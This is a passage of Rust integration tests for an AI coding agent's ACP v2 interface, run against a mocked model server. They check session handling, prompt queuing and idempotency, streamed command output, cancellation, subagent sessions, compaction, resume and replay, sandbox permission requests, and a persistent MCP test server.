        for k in ["allOf", "anyOf", "oneOf"] {
            for b in d[k].as_array().into_iter().flatten() {
                if let Some(r) = b["$ref"].as_str() {
                    out.extend(self.props(r.trim_start_matches("#/$defs/")));
                }
                out.extend(b["properties"].as_object().into_iter().flat_map(|o| o.keys().cloned()));
                for bb in b["allOf"].as_array().into_iter().flatten() {
                    if let Some(r) = bb["$ref"].as_str() {
                        out.extend(self.props(r.trim_start_matches("#/$defs/")));
                    }
                }
            }
        }
        out
    }

    /// Stricter than the schema, whose unions end in an open "other" branch: the update's kind is one the schema
    /// names, and each of its fields is one that kind declares.
    fn check_known(&self, update: &Value) {
        let kind = update["sessionUpdate"].as_str().unwrap();
        let variant = self.0["$defs"]["SessionUpdate"]["anyOf"].as_array().unwrap().iter()
            .find(|b| b["properties"]["sessionUpdate"]["const"] == kind)
            .unwrap_or_else(|| panic!("{kind} is not an update the schema knows"));
        let def = variant["allOf"][0]["$ref"].as_str().unwrap().trim_start_matches("#/$defs/");
        let props = self.props(def);
        for k in update.as_object().unwrap().keys().filter(|k| *k != "sessionUpdate") {
            assert!(props.contains(k), "{kind} has no field {k} ({def} declares {props:?}): {update}");
        }
    }

    /// Every message prima sent: notifications, its requests to the client, and its answers to *calls* (id → method).
    fn check_all(&self, seen: &[Value], calls: &std::collections::HashMap<u64, String>) {
        for m in seen {
            match m["method"].as_str() {
                Some("session/update") => {
                    self.check("UpdateSessionNotification", &m["params"], "an update");
                    self.check_known(&m["params"]["update"]);
                }
                Some("session/request_permission") => self.check("RequestPermissionRequest", &m["params"], "a permission request"),
                Some("$/cancel_request") => self.check("CancelRequestNotification", &m["params"], "a cancel"),
                Some(other) => panic!("prima sent {other}"),
                None => {
                    let Some(method) = m["id"].as_u64().and_then(|i| calls.get(&i)) else { continue };
                    if m.get("error").is_some() {
                        continue;
                    }
                    let def = self.0["x-methods"]["agent"][method]["result"].as_str().unwrap().trim_start_matches("#/$defs/").to_string();
                    self.check(&def, &m["result"], &format!("the answer to {method}"));
                }
            }
        }
    }
}

/// A v2 client's view: the calls it made, to check prima's answers by.
struct Acp2 {
    acp: Acp,
    calls: std::collections::HashMap<u64, String>,
    next: u64,
}

impl Acp2 {
    fn start(home: &std::path::Path, args: &[&str]) -> Self {
        let mut c = Self { acp: Acp::start(home, args), calls: Default::default(), next: 0 };
        let init = c.call("initialize", json!({"protocolVersion": 2, "info": {"name": "test", "version": "1"}, "capabilities": {}}));
        assert_eq!(init["result"]["protocolVersion"], 2, "{init}");
        c
    }

    fn send(&mut self, method: &str, params: Value) -> u64 {
        self.next += 1;
        self.calls.insert(self.next, method.to_string());
        self.acp.send(json!({"jsonrpc": "2.0", "id": self.next, "method": method, "params": params}));
        self.next
    }

    /// The answer to request *id*, whether already read or still to come.
    fn answer(&mut self, id: u64) -> Value {
        let is = |v: &Value| v["id"] == id && v.get("method").is_none();
        if let Some(v) = self.acp.seen.iter().find(|v| is(v)) {
            return v.clone();
        }
        self.acp.until(is)
    }

    fn call(&mut self, method: &str, params: Value) -> Value {
        let id = self.send(method, params);
        self.answer(id)
    }

    fn updates(&self, session: &str) -> Vec<Value> {
        self.acp.seen.iter().filter(|v| v["method"] == "session/update" && v["params"]["sessionId"] == session).map(|v| v["params"]["update"].clone()).collect()
    }

    /// The first update matching *f* from message *from* on, whether already read or still to come.
    fn update_since(&mut self, from: usize, f: impl Fn(&Value) -> bool) -> Value {
        let is = |v: &Value| v["method"] == "session/update" && f(&v["params"]["update"]);
        if let Some(v) = self.acp.seen[from.min(self.acp.seen.len())..].iter().find(|v| is(v)) {
            return v.clone();
        }
        self.acp.until(is)
    }

    /// The first message matching *f* from message *from* on, whether already read or still to come.
    fn message_since(&mut self, from: usize, f: impl Fn(&Value) -> bool) -> Value {
        if let Some(v) = self.acp.seen[from.min(self.acp.seen.len())..].iter().find(|v| f(v)) {
            return v.clone();
        }
        self.acp.until(f)
    }

    /// The session going idle after message *from*.
    fn idle_since(&mut self, from: usize) -> Value {
        self.update_since(from, |u| u["state"] == "idle")
    }

    fn mark(&self) -> usize {
        self.acp.seen.len()
    }
}

#[test]
fn an_editor_speaks_acp_2_with_prima() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, seen_requests) = serve(|body, _| {
        let last = body["messages"].as_array().unwrap().last().unwrap().to_string();
        if last.contains("take your time") {
            std::thread::sleep(std::time::Duration::from_millis(1500));
            return sse(&[json!({"type": "text", "text": "slow one done"})], "end_turn");
        }
        if last.contains("outside please") {
            return sse(&[json!({"type": "tool_use", "id": "e1", "input": {"command": "echo out > ../outside2.txt", "escalate": true}})], "tool_use");
        }
        if last.contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "done"})], "end_turn");
        }
        if last.contains("write a.txt") {
            return sse(&[json!({"type": "text", "text": "Writing it."}), json!({"type": "tool_use", "id": "c1", "input": {"command": "echo hi > a.txt"}})], "tool_use");
        }
        sse(&[json!({"type": "text", "text": "ok"})], "end_turn")
    });
    let (_root, home, work) = setup(port);
    let schema = Schema::load();

    // Nothing before initialize; initialize again with the same version is answered (a reloaded web page), with
    // another refused.
    let mut early = Acp::start(&home, &[]);
    let r = early.call(1, "session/list", json!({}));
    assert_eq!(r["error"]["code"], -32600, "{r}");
    let v1 = json!({"protocolVersion": 1, "clientCapabilities": {}, "clientInfo": {"name": "t", "version": "1"}});
    assert_eq!(early.call(2, "initialize", v1.clone())["result"]["protocolVersion"], 1);
    assert!(early.call(3, "_prima/sessions", json!({})).get("error").is_none());
    assert_eq!(early.call(4, "initialize", v1)["result"]["protocolVersion"], 1, "a page reload");
    let r = early.call(5, "initialize", json!({"protocolVersion": 2, "info": {"name": "t", "version": "1"}}));
    assert_eq!(r["error"]["code"], -32600, "{r}");
    drop(early);

    let mut c = Acp2::start(&home, &["--mode", "ask"]);
    schema.check("InitializeResponse", &c.acp.seen[0]["result"], "initialize");
    assert_eq!(c.acp.seen[0]["result"]["_meta"]["steering"]["supported"], true);
    let new = c.call("session/new", json!({"cwd": work}));
    let sid = new["result"]["sessionId"].as_str().unwrap().to_string();
    let config = &new["result"]["configOptions"];
    assert!(config.as_array().unwrap().iter().any(|o| o["configId"] == "mode" && o["currentValue"] == "ask"), "{config}");
    assert!(new["result"]["availableCommands"].as_array().unwrap().iter().any(|o| o["name"] == "review"));

    // The prompt is answered with its message id once it is in; the turn's end is the session going idle.
    let at = c.mark();
    let r = c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "write a.txt"}], "idempotencyKey": "k1"}));
    let first_id = r["result"]["messageId"].as_str().unwrap_or_else(|| panic!("{r}")).to_string();
    let idle = c.idle_since(at);
    assert_eq!(idle["params"]["update"]["stopReason"], "end_turn");
    let pos = |v: &Value| c.acp.seen.iter().position(|s| s == v).unwrap();
    assert!(pos(&r) < pos(&idle), "the prompt is answered when its message is in, before the turn ends");
    assert_eq!(std::fs::read_to_string(work.join("a.txt")).unwrap(), "hi\n");
    let ups = c.updates(&sid);
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "user_message" && u["messageId"] == first_id.as_str()));
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "agent_message_chunk" && u["content"]["text"] == "Writing it."));
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "tool_call_update" && u["toolCallId"] == "c1" && u["status"] == "completed"));
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "usage_update"));
    assert!(!ups.iter().any(|u| u["sessionUpdate"] == "tool_call"), "v1's tool_call is gone in v2");
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "session_info_update" && u["title"] == "write a.txt"), "titled by its first message");

    // A retry with the same key is the same message, not a second one.
    let requests_before = seen_requests.lock().unwrap().len();
    let r = c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "write a.txt"}], "idempotencyKey": "k1"}));
    assert_eq!(r["result"]["messageId"], first_id.as_str());
    assert_eq!(seen_requests.lock().unwrap().len(), requests_before);

    // A prompt sent while the model works is taken at its next step, not refused.
    let at = c.mark();
    let slow = c.send("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "take your time"}]}));
    c.update_since(at, |u| u["state"] == "running");
    let queued = c.send("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "and then this"}]}));
    let a = c.answer(slow);
    let b = c.answer(queued);
    assert!(a["result"]["messageId"].is_string() && b["result"]["messageId"].is_string(), "{a} {b}");
    let inserted = c.update_since(at, |u| u["sessionUpdate"] == "user_message" && u["content"][0]["text"] == "and then this");
    assert_eq!(inserted["params"]["update"]["messageId"], b["result"]["messageId"]);
    let idle = c.idle_since(at);
    assert_eq!(idle["params"]["update"]["stopReason"], "end_turn");
    assert!(c.updates(&sid).iter().any(|u| u["sessionUpdate"] == "agent_message_chunk" && u["content"]["text"] == "ok"), "the queued prompt was answered too");

    // A command outside the sandbox: the session waits on the person, who is asked with v2's shape.
    let at = c.mark();
    let p = c.send("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "outside please"}]}));
    let ask = c.acp.until(|v| v["method"] == "session/request_permission");
    assert_eq!(ask["params"]["subject"]["type"], "command");
    assert_eq!(ask["params"]["subject"]["cwd"], json!(work));
    assert!(c.updates(&sid).iter().any(|u| u["state"] == "requires_action"));
    c.acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"outcome": {"outcome": "selected", "optionId": "allow"}}}));
    c.answer(p);
    c.idle_since(at);
    assert!(work.parent().unwrap().join("outside2.txt").exists());

    // Settings, title and the list.
    let r = c.call("session/set_config_option", json!({"sessionId": sid, "configId": "mode", "type": "id", "value": "auto"}));
    assert!(r["result"]["configOptions"].as_array().unwrap().iter().any(|o| o["configId"] == "mode" && o["currentValue"] == "auto"), "{r}");
    let r = c.call("session/set_title", json!({"sessionId": sid, "title": "acp two"}));
    assert_eq!(r["result"]["title"], "acp two");
    // The folder named through a symlink is the same folder.
    let link = work.parent().unwrap().join("work-link");
    std::os::unix::fs::symlink(&work, &link).unwrap();
    let list = c.call("session/list", json!({"cwd": link}));
    let entry = list["result"]["sessions"].as_array().unwrap().iter().find(|s| s["sessionId"] == sid.as_str()).cloned().unwrap();
    assert_eq!(entry["title"], "acp two");
    assert!(entry["updatedAt"].as_str().unwrap().ends_with('Z'));
    schema.check_all(&c.acp.seen, &c.calls);
    drop(c);

    // Another process resumes it: the same message ids, replay_complete once, then where the session stands.
    let mut c = Acp2::start(&home, &[]);
    let r = c.call("session/resume", json!({"sessionId": sid, "cwd": work, "replayFrom": {"type": "start"}}));
    assert!(r.get("error").is_none(), "{r}");
    let ups = c.updates(&sid);
    let complete = ups.iter().position(|u| u["sessionUpdate"] == "replay_complete").expect("replay_complete");
    assert_eq!(ups.iter().filter(|u| u["sessionUpdate"] == "replay_complete").count(), 1);
    assert!(ups[..complete].iter().any(|u| u["sessionUpdate"] == "user_message" && u["messageId"] == first_id.as_str()), "{ups:#?}");
    assert!(ups[..complete].iter().any(|u| u["sessionUpdate"] == "tool_call_update" && u["toolCallId"] == "c1" && u["status"] == "completed"));
    assert!(ups[complete..].iter().any(|u| u["sessionUpdate"] == "state_update"));
    let r = c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "write a.txt"}], "idempotencyKey": "k1"}));
    assert_eq!(r["result"]["messageId"], first_id.as_str(), "the key is kept across a restart");

    // Closed, the session is unknown here, with its id in the error; deleted, it leaves the list.
    assert_eq!(c.call("session/close", json!({"sessionId": sid}))["result"], json!({}));
    let r = c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "hi"}]}));
    assert_eq!(r["error"]["code"], -32002);
    assert_eq!(r["error"]["data"]["sessionId"], sid.as_str());
    assert_eq!(c.call("session/delete", json!({"sessionId": sid}))["result"], json!({}));
    let list = c.call("session/list", json!({}));
    assert!(!list["result"]["sessions"].as_array().unwrap().iter().any(|s| s["sessionId"] == sid.as_str()));
    schema.check_all(&c.acp.seen, &c.calls);
}

#[test]
fn the_acp_2_schema_check_rejects_what_it_should() {
    let schema = Schema::load();
    let ok = json!({"sessionId": "s", "update": {"sessionUpdate": "tool_call_update", "toolCallId": "c1", "status": "completed"}});
    schema.check("UpdateSessionNotification", &ok, "a good update");
    for bad in [
        json!({"update": {"sessionUpdate": "tool_call_update", "toolCallId": "c1"}}),
        json!({"sessionId": "s", "update": {"sessionUpdate": "tool_call_update"}}),
        json!({"sessionId": "s", "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "x"}}}),
        json!({"sessionId": "s", "update": {"sessionUpdate": "usage_update", "cost": {"amount": 1.0}}}),
    ] {
        let r = std::panic::catch_unwind(|| schema.check("UpdateSessionNotification", &bad, "a bad update"));
        assert!(r.is_err(), "accepted {bad}");
    }
    // What the schema's open unions let through, the stricter check does not.
    for bad in [json!({"sessionUpdate": "tool_call", "toolCallId": "c1"}), json!({"sessionUpdate": "notice", "severity": "info", "title": "t", "text": "x"})] {
        assert!(std::panic::catch_unwind(|| schema.check_known(&bad)).is_err(), "accepted {bad}");
    }
}

#[test]
fn acp_2_streams_output_cancels_one_command_and_reports_the_changes() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, seen_requests) = serve(|body, _| {
        let last = body["messages"].as_array().unwrap().last().unwrap().to_string();
        if last.contains("tool_result") {
            sse(&[json!({"type": "text", "text": "after the command"})], "end_turn")
        } else if last.contains("count slowly") {
            sse(&[json!({"type": "tool_use", "id": "s1",
                "input": {"command": "for i in 1 2 3; do echo line$i; sleep 0.4; done; echo made > made.txt"}})], "tool_use")
        } else {
            sse(&[json!({"type": "tool_use", "id": "w1", "input": {"command": "echo waiting; sleep 30"}})], "tool_use")
        }
    });
    let (_root, home, work) = setup(port);
    let schema = Schema::load();
    let mut c = Acp2::start(&home, &[]);
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();

    // Output arrives while the command runs; its terminal ends with the exit code; the turn ends with the changes.
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "count slowly"}]}));
    c.idle_since(at);
    let ups = c.updates(&sid);
    let pos = |f: &dyn Fn(&Value) -> bool| ups.iter().position(f);
    let first_chunk = pos(&|u| u["sessionUpdate"] == "terminal_output_chunk" && u["terminalId"] == "t-s1").expect("output chunks");
    let done = pos(&|u| u["sessionUpdate"] == "tool_call_update" && u["toolCallId"] == "s1" && u["status"] == "completed").unwrap();
    assert!(first_chunk < done);
    let chunks: Vec<&Value> = ups.iter().filter(|u| u["sessionUpdate"] == "terminal_output_chunk").collect();
    assert!(chunks.len() >= 2, "the output came in pieces as it was written: {chunks:?}");
    use base64::Engine;
    let all: String = chunks.iter().map(|u| String::from_utf8(base64::engine::general_purpose::STANDARD.decode(u["data"].as_str().unwrap()).unwrap()).unwrap()).collect();
    assert_eq!(all, "line1\nline2\nline3\n");
    assert!(ups.iter().any(|u| u["sessionUpdate"] == "terminal_update" && u["exitStatus"]["exitCode"] == 0));
    let diff = ups.iter().find(|u| u["kind"] == "edit").expect("the turn's changes");
    let made = work.join("made.txt").display().to_string();
    assert_eq!(diff["content"][0]["changes"], json!([{"operation": "add", "path": made}]));
    assert!(diff["content"][0]["patch"]["text"].as_str().unwrap().contains(&format!("+++ {made}")), "{diff}");

    // One command cancelled: it stops, and the turn goes on without it.
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "wait"}]}));
    c.update_since(at, |u| u["sessionUpdate"] == "terminal_output_chunk" && u["terminalId"] == "t-w1");
    let r = c.call("tool_call/cancel", json!({"sessionId": sid, "toolCallId": "w1"}));
    assert_eq!(r["result"], json!({}), "{r}");
    let cancelled = c.update_since(at, |u| u["toolCallId"] == "w1" && u["status"] == "cancelled");
    assert!(cancelled["params"]["update"]["content"].to_string().contains("interrupted"));
    let idle = c.idle_since(at);
    assert_eq!(idle["params"]["update"]["stopReason"], "end_turn", "the turn was not cancelled");
    assert!(c.updates(&sid).iter().any(|u| u["content"]["text"] == "after the command"));
    let last = seen_requests.lock().unwrap().last().unwrap().body["messages"].to_string();
    assert!(last.contains("interrupted by the person"), "the model was told: {last}");
    let r = c.call("tool_call/cancel", json!({"sessionId": sid, "toolCallId": "w1"}));
    assert_eq!(r["error"]["code"], -32602, "nothing to cancel any more");
    schema.check_all(&c.acp.seen, &c.calls);
}

#[test]
fn acp_2_shows_subagents_as_their_own_sessions() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, _seen) = background_api(vec![format!("{exe} agent start 'JOB: SLOW'"), format!("{exe} agent wait a1")]);
    let (_root, home, work) = setup(port);
    let schema = Schema::load();
    let mut c = Acp2::start(&home, &[]);
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "start one"}]}));

    // The subagent is announced in the parent's session, and its own conversation comes under its session id.
    let announced = c.update_since(at, |u| u["sessionUpdate"] == "subagent_update");
    assert_eq!(announced["params"]["sessionId"], sid.as_str());
    let child = announced["params"]["update"]["sessionId"].as_str().unwrap().to_string();
    assert_ne!(child, sid);
    let task = c.update_since(at, |u| u["sessionUpdate"] == "session_message");
    let task_id = task["params"]["update"]["messageId"].as_str().unwrap().to_string();
    assert_eq!(task["params"]["sessionId"], child.as_str());
    assert_eq!(task["params"]["update"]["senderSessionId"], sid.as_str());
    assert!(task["params"]["update"]["content"][0]["text"].as_str().unwrap().contains("JOB: SLOW"));
    let cmd = c.update_since(at, |u| u["sessionUpdate"] == "tool_call_update" && u["rawInput"]["command"].as_str().is_some_and(|c| c.contains("late-sub")));
    assert_eq!(cmd["params"]["sessionId"], child.as_str(), "the subagent's command is in its own session");

    // Cancelling the subagent's session pauses it; the parent goes on.
    c.acp.send(json!({"jsonrpc": "2.0", "method": "session/cancel", "params": {"sessionId": child}}));
    let paused = c.update_since(at, |u| u["sessionUpdate"] == "subagent_update" && u["state"]["stopReason"] == "cancelled");
    assert_eq!(paused["params"]["update"]["sessionId"], child.as_str());
    c.idle_since(at);
    assert!(!work.join("late-sub.txt").exists(), "its command was stopped");
    schema.check_all(&c.acp.seen, &c.calls);
    drop(c);

    // Resumed elsewhere: the subagent comes back with its own conversation and its own replay_complete.
    let mut c = Acp2::start(&home, &[]);
    let r = c.call("session/resume", json!({"sessionId": sid, "cwd": work, "replayFrom": {"type": "start"}}));
    assert!(r.get("error").is_none(), "{r}");
    let seen: Vec<(String, Value)> = c.acp.seen.iter().filter(|v| v["method"] == "session/update")
        .map(|v| (v["params"]["sessionId"].as_str().unwrap().to_string(), v["params"]["update"].clone())).collect();
    let at = |f: &dyn Fn(&(String, Value)) -> bool| seen.iter().position(f).unwrap_or_else(|| panic!("{seen:#?}"));
    let announce = at(&|(s, u)| s == &sid && u["sessionUpdate"] == "subagent_update" && u["sessionId"] == child.as_str());
    let child_history = at(&|(s, u)| s == &child && u["sessionUpdate"] == "session_message" && u["messageId"] == task_id.as_str() && u["senderSessionId"] == sid.as_str());
    let child_done = at(&|(s, u)| s == &child && u["sessionUpdate"] == "replay_complete");
    let parent_done = at(&|(s, u)| s == &sid && u["sessionUpdate"] == "replay_complete");
    assert!(announce < child_history && child_history < child_done && child_done < parent_done, "{announce} {child_history} {child_done} {parent_done}");
    let r = c.call("session/resume", json!({"sessionId": child, "cwd": work}));
    assert_eq!(r["error"]["code"], -32602, "a subagent's session is resumed through its parent: {r}");
    schema.check_all(&c.acp.seen, &c.calls);
}

#[test]
fn acp_2_edges_errors_compaction_cancels_closes_and_wakes() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, seen_requests) = serve(|body, _| {
        if body["system"].to_string().contains("You summarize the earlier part") {
            return sse(&[json!({"type": "text", "text": "## Summary: two replies"})], "end_turn");
        }
        // The newest block: after an empty reply the next message joins the same user turn.
        let last = body["messages"].as_array().unwrap().last().unwrap()["content"].as_array().and_then(|c| c.last().cloned()).unwrap_or_default().to_string();
        if last.contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "after"})], "end_turn");
        }
        if last.contains("say nothing") {
            return sse(&[], "end_turn");
        }
        if last.contains("two parts") {
            return sse(&[json!({"type": "text", "text": "part one"}), json!({"type": "tool_use", "id": "x1", "input": {"command": "true"}}), json!({"type": "text", "text": "part two"})], "tool_use");
        }
        if last.contains("outside please") {
            return sse(&[json!({"type": "tool_use", "id": "e9", "input": {"command": "echo out > ../never.txt", "escalate": true}})], "tool_use");
        }
        if last.contains("take your time") {
            std::thread::sleep(std::time::Duration::from_millis(1500));
        }
        sse(&[json!({"type": "text", "text": format!("ok {}", "x".repeat(400))})], "end_turn")
    });
    let (_root, home, work) = setup(port);
    let cfg = std::fs::read_to_string(home.join("config.toml")).unwrap();
    std::fs::write(home.join("config.toml"), format!("{cfg}[compaction]\nenabled = true\nthreshold_tokens = 300\nkeep_recent_tokens = 10\n")).unwrap();
    let schema = Schema::load();
    let mut c = Acp2::start(&home, &["--mode", "ask"]);
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let prompt = |c: &mut Acp2, t: &str| c.send("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": t}]}));

    // An empty reply: the turn ends in error, with the error.
    let at = c.mark();
    prompt(&mut c, "say nothing");
    let idle = c.idle_since(at);
    assert_eq!(idle["params"]["update"]["stopReason"], "error");
    assert!(idle["params"]["update"]["error"]["message"].as_str().unwrap().contains("empty reply"), "{idle}");

    // Two text blocks in one reply are two messages, also when replayed.
    let at = c.mark();
    prompt(&mut c, "two parts");
    c.idle_since(at);

    // The context grows past the threshold: compaction is reported, with its summary.
    for _ in 0..2 {
        let at = c.mark();
        prompt(&mut c, &format!("go on {}", "y".repeat(8000)));
        c.idle_since(at);
    }
    let done = c.updates(&sid).into_iter().find(|u| u["sessionUpdate"] == "compaction_update" && u["status"] == "completed").unwrap_or_else(|| panic!("a compaction: {:#?}", c.updates(&sid).iter().filter(|u| matches!(u["sessionUpdate"].as_str(), Some("notice" | "usage_update" | "compaction_update"))).collect::<Vec<_>>()));
    assert!(done["summary"][0]["text"].as_str().unwrap().contains("two replies"));
    assert!(c.updates(&sid).iter().any(|u| u["sessionUpdate"] == "compaction_update" && u["status"] == "in_progress"));

    // A cancel while the person is being asked withdraws the question; the command does not run.
    let at = c.mark();
    prompt(&mut c, "outside please");
    let ask = c.acp.until(|v| v["method"] == "session/request_permission");
    c.acp.send(json!({"jsonrpc": "2.0", "method": "session/cancel", "params": {"sessionId": sid}}));
    let withdrawn = c.acp.until(|v| v["method"] == "$/cancel_request");
    assert_eq!(withdrawn["params"]["requestId"], ask["id"]);
    let idle = c.idle_since(at);
    assert_eq!(idle["params"]["update"]["stopReason"], "cancelled");
    assert!(!work.parent().unwrap().join("never.txt").exists());

    // Closing with a prompt still queued: that prompt never goes in.
    let at = c.mark();
    prompt(&mut c, "take your time");
    c.update_since(at, |u| u["state"] == "running");
    let queued = prompt(&mut c, "too late");
    std::thread::sleep(std::time::Duration::from_millis(200));
    assert_eq!(c.call("session/close", json!({"sessionId": sid}))["result"], json!({}));
    assert_eq!(c.answer(queued)["error"]["code"], -32800);
    schema.check_all(&c.acp.seen, &c.calls);
    drop(c);

    let mut c = Acp2::start(&home, &[]);
    c.call("session/resume", json!({"sessionId": sid, "cwd": work, "replayFrom": {"type": "start"}}));
    let parts: Vec<Value> = c.updates(&sid).into_iter().filter(|u| u["sessionUpdate"] == "agent_message" && u["content"][0]["text"].as_str().is_some_and(|t| t.starts_with("part"))).collect();
    assert_eq!(parts.len(), 2, "{parts:?}");
    assert_ne!(parts[0]["messageId"], parts[1]["messageId"]);
    assert!(c.updates(&sid).iter().any(|u| u["sessionUpdate"] == "compaction_update"), "the compaction is replayed");
    schema.check_all(&c.acp.seen, &c.calls);
    let _ = seen_requests;
}

#[test]
fn acp_2_asks_for_a_subagent_under_its_session_and_wakes_its_idle_parent() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = background_api(vec![format!("{exe} agent start 'JOB: OUT'")]);
    let (_root, home, work) = setup(port);
    let schema = Schema::load();
    let mut c = Acp2::start(&home, &["--mode", "ask"]);
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "start one"}]}));
    // The parent's turn ends while the subagent works on: it is in the background.
    c.idle_since(at);
    let child = c.update_since(at, |u| u["sessionUpdate"] == "subagent_update")["params"]["update"]["sessionId"].as_str().unwrap().to_string();
    let idle = c.update_since(at, |u| u["state"] == "idle" && u["background"].is_array());
    assert_eq!(idle["params"]["update"]["background"], json!([{"type": "subagent", "sessionId": child}]), "{idle}");
    // The subagent's command outside the sandbox is put to the person under the subagent's session.
    let ask = c.message_since(at, |v| v["method"] == "session/request_permission");
    assert_eq!(ask["params"]["sessionId"], child.as_str());
    c.acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"outcome": {"outcome": "selected", "optionId": "allow"}}}));
    // Its report wakes the idle parent, which takes it up in a turn of its own.
    let after = c.mark();
    let parent = |v: &Value| v["method"] == "session/update" && v["params"]["sessionId"] == sid.as_str();
    let running = c.message_since(after, |v| parent(v) && v["params"]["update"]["state"] == "running");
    let woke = after + c.acp.seen[after..].iter().position(|v| *v == running).unwrap();
    let idle = c.message_since(woke + 1, |v| parent(v) && v["params"]["update"]["state"] == "idle");
    assert_eq!(idle["params"]["update"]["stopReason"], "end_turn");
    assert!(work.parent().unwrap().join("child-out.txt").exists());
    let reqs: Vec<String> = seen.lock().unwrap().iter().map(|r| {
        let m = r.body["messages"].to_string();
        format!("job={} report={} n={}", m.contains("JOB:"), m.contains("Subagent a1"), r.body["messages"].as_array().unwrap().len())
    }).collect();
    let states: Vec<String> = c.acp.seen.iter().filter(|v| parent(v)).map(|v| { let u = &v["params"]["update"]; format!("{}:{}{}", u["sessionUpdate"].as_str().unwrap_or(""), u["state"].as_str().unwrap_or(""), u["title"].as_str().map(|t| format!(" {t}")).unwrap_or_default()) }).collect();
    // The parent was given the report: in the turn it woke for, or (under load, the report arriving before its
    // first turn ended) in that one.
    let given = seen.lock().unwrap().iter().any(|r| !r.body["messages"][0].to_string().contains("JOB:") && r.body["messages"].to_string().contains("Subagent a1"));
    assert!(given, "the parent was given the report: {reqs:?} {states:?}");
    schema.check_all(&c.acp.seen, &c.calls);
}

const COUNTER_SERVER: &str = r#"
import json, sys, time
n = 0
def send(m): sys.stdout.write(json.dumps(m) + "\n"); sys.stdout.flush()
for line in sys.stdin:
    m = json.loads(line)
    meth, i = m.get("method"), m.get("id")
    if meth == "initialize":
        send({"jsonrpc": "2.0", "id": i, "result": {"protocolVersion": "2025-06-18", "capabilities": {}}})
    elif meth == "tools/list":
        send({"jsonrpc": "2.0", "id": i, "result": {"tools": [{"name": "bump"}, {"name": "stall"}]}})
    elif meth == "tools/call":
        if m["params"]["name"] == "stall":
            time.sleep(60)
        if m["params"]["name"] == "probe":
            try:
                open(m["params"]["arguments"]["path"], "w").write("x")
                said = "write allowed"
            except OSError:
                said = "write denied"
            send({"jsonrpc": "2.0", "id": i, "result": {"content": [{"type": "text", "text": said}]}})
            continue
        n += 1
        send({"jsonrpc": "2.0", "id": i, "result": {"content": [{"type": "text", "text": "count %d" % n}]}})
"#;

#[test]
fn a_persistent_mcp_server_keeps_its_state_per_side_of_the_sandbox() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let e2 = exe.clone();
    let (port, seen) = serve(move |body, _| {
        if body.get("output_config").and_then(|o| o.get("format")).is_some() {
            return sse(&[json!({"type": "text", "text": "{\"decision\":\"allow\",\"reason\":\"asked for\"}"})], "end_turn");
        }
        let bump = format!("{e2} mcp call ctr bump");
        let step = |id: &str, input: Value| sse(&[json!({"type": "tool_use", "id": id, "input": input})], "tool_use");
        match body["messages"].to_string().matches("tool_result").count() {
            0 => step("b1", json!({"command": bump})),
            1 => step("b2", json!({"command": bump})),
            // Outside the sandbox, after review: another server, its own count.
            2 => step("b3", json!({"command": bump, "escalate": true})),
            // Cut short in the middle of a call.
            3 => step("b4", json!({"command": format!("{e2} mcp call ctr stall"), "timeout_s": 2})),
            4 => step("b5", json!({"command": bump})),
            // Relative: the server's own directory, prima's home, which the sandbox does not let it write.
            5 => step("b6", json!({"command": format!("{e2} mcp call ctr probe '{{\"path\": \"probe.txt\"}}'")})),
            _ => sse(&[json!({"type": "text", "text": "done"})], "end_turn"),
        }
    });
    let (_root, home, work) = setup(port);
    let script = home.join("counter.py");
    std::fs::write(&script, COUNTER_SERVER).unwrap();
    std::fs::write(home.join("mcp.toml"), format!("[ctr]\ncommand = \"python3\"\nargs = [{:?}]\npersistent = true\n", script.display().to_string())).unwrap();
    let out = prima(&home, &work, "count");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let seen = seen.lock().unwrap();
    let results: Vec<String> = seen
        .iter()
        .filter(|r| r.body.get("output_config").and_then(|o| o.get("format")).is_none())
        .filter_map(|r| r.body["messages"].as_array().unwrap().last().map(|m| m.to_string()))
        .collect();
